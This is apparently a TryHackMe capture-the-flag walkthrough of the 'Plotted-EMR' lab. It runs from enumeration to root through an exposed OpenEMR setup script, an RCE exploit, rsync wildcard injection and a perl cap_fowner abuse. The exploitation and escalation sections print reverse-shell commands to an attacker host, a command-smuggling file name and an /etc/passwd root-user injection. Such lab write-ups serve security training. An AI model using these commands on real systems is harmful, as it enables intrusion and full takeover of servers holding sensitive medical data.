
# TryHackMe: Plotted-EMR Walkthrough 🛡️

![Plotted-EMR Banner](./PoC/13d69de587c24fa3895fbab834b0efd1.png)

## 📋 Room Information

* **Platform:** TryHackMe
* **Room Name:** Plotted-EMR
* **Difficulty:** Hard
* **Category / Domain:** Web Exploitation / Linux Privilege Escalation
* **Author:** MD.SYFUL HAQUE
* **Tools Used:** `nmap`, `gobuster`, `python3`, `netcat`, `openssl`


## 📝 Executive Summary

**Plotted-EMR** is a hard-difficulty Linux machine on TryHackMe that simulates a compromised healthcare management environment running a misconfigured **OpenEMR** web application. The assessment begins with port and directory enumeration, revealing an exposed `setup.php` installation script on an alternative HTTP port (`8890`). By completing the installation and leveraging a known Authenticated Remote Code Execution (RCE) vulnerability in OpenEMR, initial low-privilege access is gained as `www-data`. 

Privilege escalation follows a two-stage path. First, lateral movement to the `plot_admin` user is achieved by exploiting a wildcard injection vulnerability in a scheduled `rsync` cron job. Finally, full `root` compromise is accomplished by abusing the `cap_fowner` Linux capability assigned to the `/usr/bin/perl` binary to take ownership of `/etc/passwd` and inject a privileged administrative user.


## 🎯 Scenario & Overview

### Scenario
You have been tasked with conducting a comprehensive penetration test on a target server hosting **Plotted-EMR**, an electronic medical records (EMR) management system. Your primary objective is to identify security misconfigurations, gain initial foothold on the server, escalate privileges through the internal environment, and retrieve both the `user.txt` and `root.txt` flags to demonstrate full system compromise.

### Overview
The target machine runs a Linux environment hosting multiple web services alongside a database backend. During reconnaissance, an exposed installation script for **OpenEMR** is discovered on a non-standard port, allowing unauthorized configuration and subsequent exploitation via an Authenticated Remote Code Execution (RCE) vulnerability. Post-exploitation enumeration uncovers insecurely configured scheduled tasks (`cronjobs`) and overly permissive Linux file capabilities, which are chained together to elevate privileges from a restricted web service account (`www-data`) to `plot_admin`, and ultimately to `root`.

### Attack Path Summary
1. **Reconnaissance & Enumeration:** Port scanning (`nmap`) and web directory brute-forcing (`gobuster`) to discover the OpenEMR portal on port `8890`.
2. **Initial Access:** Completing the exposed `setup.php` configuration and exploiting OpenEMR RCE to obtain a reverse shell as `www-data`.
3. **Privilege Escalation (User):** Exploiting an `rsync` wildcard injection vulnerability in a scheduled cron job to pivot to `plot_admin`.
4. **Privilege Escalation (Root):** Abusing the `cap_fowner` capability on `/usr/bin/perl` to modify `/etc/passwd` and achieve `root` access.

---

## 🛠️ Tools Used & Lab Environment

### Lab Environment
* **Attacking Machine:** Kali Linux (VirtualBox / VMware)
* **Network Connection:** TryHackMe OpenVPN (`tun0` interface)
* **Target Machine:** Plotted-EMR (Ubuntu Linux)
* **Target Services:** Apache HTTP (`80`, `8890`), OpenSSH (`22`), vsftpd (`21`), MariaDB/MySQL (`5900`)

### Tools Used
* **`nmap`:** Network discovery, port scanning, and service version enumeration.
* **`gobuster`:** Web directory and file brute-forcing to locate hidden endpoints (`/portal`).
* **`curl` / Web Browser:** Interacting with the OpenEMR web interface and completing `setup.php`.
* **`python3`:** Executing the OpenEMR Authenticated Remote Code Execution (RCE) exploit script.
* **`netcat` (`nc`):** Catching reverse shells across multiple privilege escalation stages.
* **`openssl`:** Generating a salted password hash to inject a new `root` user into `/etc/passwd`.


## 🔍 1. Reconnaissance & Enumeration

### 1. Port Scanning (Rustscan)
To identify open ports and running services on the target machine, a full TCP port scan with default scripts and service version detection was executed using `Rustscan`:

```bash
rustscan -a 10.48.140.119 --ulimit 5000 -- -A -sS -sV -sC -oN scan_results.txt
```

#### Scan Results
```text
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.41 ((Ubuntu))
5900/tcp open  mysql   MariaDB (unauthorized)
8890/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
```

* **Port 21 (FTP):** Allows anonymous login, though it contains no sensitive files or useful credentials.
* **Port 22 (SSH):** Standard OpenSSH service running on Ubuntu.
* **Port 80 (HTTP):** Default Apache web server hosting a static/placeholder page.
* **Port 5900 (MySQL):** MariaDB database service exposed externally.
* **Port 8890 (HTTP):** Secondary Apache web server hosting the target application.


### 2. Web Enumeration (Port 80)
Navigating to `http://10.48.140.119` on port `80` displays the standard **Apache2 Ubuntu Default Page**, confirming that the web server is active with no custom application hosted on the root path.

> **Figure 1:** Default Apache2 Ubuntu landing page hosted on port 80 (`http://10.48.140.119`).
> `![Apache2 Default Page](images/apache_default.png)`


### 3. Web Enumeration (Port 8890)
Accessing the secondary HTTP service at `http://10.48.140.119:8890` also renders the **Apache2 Ubuntu Default Page** on the root directory, indicating that any hosted web application resides within a hidden subdirectory.

> **Figure 2:** Secondary Apache2 instance running on port 8890 (`http://10.48.140.119:8890`).
> `![Apache2 Port 8890](images/apache_8890.png)`

### 4. Inspecting Port 80 Endpoints (Rabbit Hole Analysis)
Manual inspection of the `/admin`, `/shadow`, and `/passwd` files discovered earlier on port `80` revealed Base64-encoded strings. Decoding these strings in the terminal confirmed they were intentional decoys (rabbit holes):

```bash
echo 'dGhpcyBtaWdodCBiZSBhIHVzZXJuYW1l' | base64 -d
# Output: this might be a username

echo 'aHR0cHM6Ly93d3cueW91dHViZS5jb20vd2F0Y2g/dj1kUXc0dzlXZ1hjUQ==' | base64 -d
# Output: https://youtube.com
```

* **Conclusion:** The endpoints on port `80` are deliberate distractions (a classic Rickroll), confirming that the actual attack vector lies within the **OpenEMR** instance on port `8890`.

> **Figure 6:** Decoding the Base64 strings from port 80, confirming a decoy/rabbit hole.
> `![Base64 Rabbit Hole](images/base64_rabbithole.png)`


### 5. Directory Brute-Forcing (Port 80)
To uncover hidden files and directories on the primary web server (`http://10.48.140.119`), a directory enumeration scan was initiated using `gobuster`:

```bash
gobuster dir -u http://10.48.140.119 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt -t 50
```

#### Discovered Endpoints
```text
/index.html           (Status: 200) [Size: 10918]
/admin                (Status: 200) [Size: 33]
/shadow               (Status: 200) [Size: 61]
/passwd               (Status: 200) [Size: 61]
```

* **Finding:** The scan identified three intriguing endpoints (`/admin`, `/shadow`, and `/passwd`) returning HTTP `200 OK` responses with small file sizes (`33` and `61` bytes), warranting manual inspection (potential rabbit holes or encoded hints).

> **Figure 3:** `gobuster` directory scan on port 80 discovering `/admin`, `/shadow`, and `/passwd`.
> `![Gobuster Port 80](images/gobuster_port80.png)`

### 6. Directory Brute-Forcing (Port 8890)
Next, directory enumeration was performed against the secondary HTTP server on port `8890` (`http://10.48.140.119:8890`) using `gobuster`:

```bash
gobuster dir -u http://10.48.140.119:8890 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt -t 50
```

#### Discovered Endpoints
```text
/index.html           (Status: 200) [Size: 10918]
/portal               (Status: 301) [Size: 322] [--> http://10.48.140.119]
/80                   (Status: 301) [Size: 318] [--> http://10.48.140.119]
```

* **Finding:** The scan uncovered two redirected directories (`301 Moved Permanently`): `/portal` and `/80`. Navigating to `/portal/` leads directly to the **OpenEMR** web application.

> **Figure 4:** `gobuster` directory scan on port 8890 discovering `/portal` and `/80`.
> `![Gobuster Port 8890](images/gobuster_port8890.png)`

### 7. Subdirectory Enumeration (`8890/portal`)
To further inspect the `8890/portal` directory (`http://10.48.140.119`), a targeted `gobuster` scan was executed:

```bash
gobuster dir -u http://10.48.140.119:8890/portal -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt -t 50
```

#### Key Discovered Files & Directories
```bash
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
images               (Status: 301) [Size: 329] [--> http://10.48.140.119:8890/portal/images/]
index.php            (Status: 302) [Size: 0] [--> interface/login/login.php?site=default]
templates            (Status: 301) [Size: 332] [--> http://10.48.140.119:8890/portal/templates/]
services             (Status: 301) [Size: 331] [--> http://10.48.140.119:8890/portal/services/]
modules              (Status: 301) [Size: 330] [--> http://10.48.140.119:8890/portal/modules/]
common               (Status: 301) [Size: 329] [--> http://10.48.140.119:8890/portal/common/]
library              (Status: 301) [Size: 330] [--> http://10.48.140.119:8890/portal/library/]
public               (Status: 301) [Size: 329] [--> http://10.48.140.119:8890/portal/public/]
version.php          (Status: 200) [Size: 0]
admin.php            (Status: 200) [Size: 937]
portal               (Status: 403) [Size: 280]
tests                (Status: 301) [Size: 328] [--> http://10.48.140.119:8890/portal/tests/]
sites                (Status: 301) [Size: 328] [--> http://10.48.140.119:8890/portal/sites/]
custom               (Status: 301) [Size: 329] [--> http://10.48.140.119:8890/portal/custom/]
contrib              (Status: 301) [Size: 330] [--> http://10.48.140.119:8890/portal/contrib/]
interface            (Status: 301) [Size: 332] [--> http://10.48.140.119:8890/portal/interface/]
vendor               (Status: 301) [Size: 329] [--> http://10.48.140.119:8890/portal/vendor/]
config               (Status: 301) [Size: 329] [--> http://10.48.140.119:8890/portal/config/]
setup.php            (Status: 200) [Size: 1214]
Documentation        (Status: 301) [Size: 336] [--> http://10.48.140.119:8890/portal/Documentation/]
sql                  (Status: 301) [Size: 326] [--> http://10.48.140.119:8890/portal/sql/]
controller.php       (Status: 403) [Size: 280]
LICENSE              (Status: 200) [Size: 35147]
ci                   (Status: 301) [Size: 325] [--> http://10.48.140.119:8890/portal/ci/]
cloud                (Status: 301) [Size: 328] [--> http://10.48.140.119:8890/portal/cloud/]
ccr                  (Status: 301) [Size: 326] [--> http://10.48.140.119:8890/portal/ccr/]
patients             (Status: 301) [Size: 331] [--> http://10.48.140.119:8890/portal/patients/]
Progress: 117226 / 882236 (13.29%)[ERROR] error on word 7f.txt: timeout occurred during the request
repositories         (Status: 301) [Size: 335] [--> http://10.48.140.119:8890/portal/repositories/]
myportal             (Status: 301) [Size: 331] [--> http://10.48.140.119:8890/portal/myportal/]
Progress: 167010 / 882236 (18.93%)^C
                                                                                                     
```

* **Critical Finding:** The scan revealed an exposed installation script at `/portal/setup.php` (`Status: 200`, `Size: 1214`) alongside `/admin.php` and `/Documentation`. Leaving `setup.php` accessible allows an attacker to initialize or reconfigure the **OpenEMR** instance.

> **Figure 5:** `gobuster` scan on `/portal` revealing the exposed `setup.php` and `admin.php` endpoints.
> `![Gobuster Portal Part 1](images/gobuster_portal_1.png)`
> `![Gobuster Portal Part 2](images/gobuster_portal_2.png)`



### 8. Application Enumeration (OpenEMR)
Accessing `http://<TARGET_IP>:8890/portal/` redirects to an **OpenEMR** login page. Further enumeration of the `/portal` directory reveals that the installation script `setup.php` was never removed from the server:

* **URL:** `http://<TARGET_IP>:8890/portal/setup.php`
* **Finding:** The setup wizard is publicly accessible, allowing an unauthenticated attacker to initialize a fresh OpenEMR database configuration and create an administrative account.

> **Figure 3:** Exposed OpenEMR `setup.php` installation interface on port 8890.
> `![OpenEMR Setup Page](images/openemr_setup.png)`


## 💥 2. Exploitation (Initial Access)

### OpenEMR Configuration and RCE
1. The setup for the new database and admin user is completed by navigating to `http://<TARGET_IP>:8890/portal/setup.php` (using MySQL port `5900`).
2. After logging in as an administrator, an Authenticated Remote Code Execution (RCE) exploit for **OpenEMR 5.0.1.3** (such as `45161.py` or `49998.py`) is utilized.

First, a `netcat` listener is started on the attacker's machine:
```bash
nc -lvnp 4444
```

Next, the exploit script is executed to obtain a reverse shell:
```bash
python3 exploit.py -u <ADMIN_USER> -p <PASSWORD> -c 'busybox nc <ATTACKER_IP> 4444 -e /bin/bash' http://<TARGET_IP>:8890/portal
```

A shell is successfully obtained as the `www-data` user.

![Reverse Shell](images/www_data_shell.png)

---

## ⬆️ 3. Privilege Escalation

### Step 1: From `www-data` to `plot_admin` (Cronjob Wildcard Injection)
The `/etc/crontab` file is examined to check the system's cronjobs:
```bash
cat /etc/crontab
```
It is observed that the `plot_admin` user executes the command `rsync -t *` within the `/var/www/html/portal/config` directory every minute. A shell can be obtained here by leveraging an **rsync wildcard injection**. A new listener is started on the attacker's machine:
```bash
nc -lvnp 5555
```

The following commands are executed on the target machine:
```bash
cd /var/www/html/portal/config
echo '#!/bin/bash' > shell.sh
echo 'busybox nc <ATTACKER_IP> 5555 -e /bin/bash' >> shell.sh
chmod +x shell.sh
touch -- "-e sh shell.sh"
```
After waiting for a while, a shell for the `plot_admin` user is obtained, and the `user.txt` flag is retrieved.

![User Flag](images/user_flag.png)

### Step 2: From `plot_admin` to `root` (Linux Capabilities)
The system is checked for any binaries with special `capabilities`:
```bash
getcap -r / 2>/dev/null
```

The results show that the `/usr/bin/perl` binary has the `cap_fowner+ep` permission, which allows for changing the ownership of any file. By leveraging this vulnerability, the ownership of the `/etc/passwd` file is changed to `plot_admin`:
```bash
/usr/bin/perl -e 'chown 1001, 1001, "/etc/passwd"'
```
*(Note: Verify the UID and GID of `plot_admin` using the `id` command.)*

Next, a new password hash is generated using `openssl`, and a new `root` user is added to the `/etc/passwd` file:
```bash
openssl passwd -1 -salt hacker pass123
echo 'hacker:\$1hacker6luIRwdGpBvXd/8/12345.:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker
```

Successful **root** access is obtained, and the `/root/root.txt` flag is retrieved.

![Root Flag](images/root_flag.png)

---

## 🏁 Flags
* **User Flag:** `THM{************************}`
* **Root Flag:** `THM{************************}`

---

## 🛡️ Key Takeaways
1. Installation files, such as `setup.php`, should never be left exposed on a production server.
2. Using wildcards (`*`) with commands like `rsync` or `tar` in cron jobs creates a risk of command injection.
3. Avoid assigning `cap_fowner` or other sensitive Linux capabilities to unnecessary binaries.
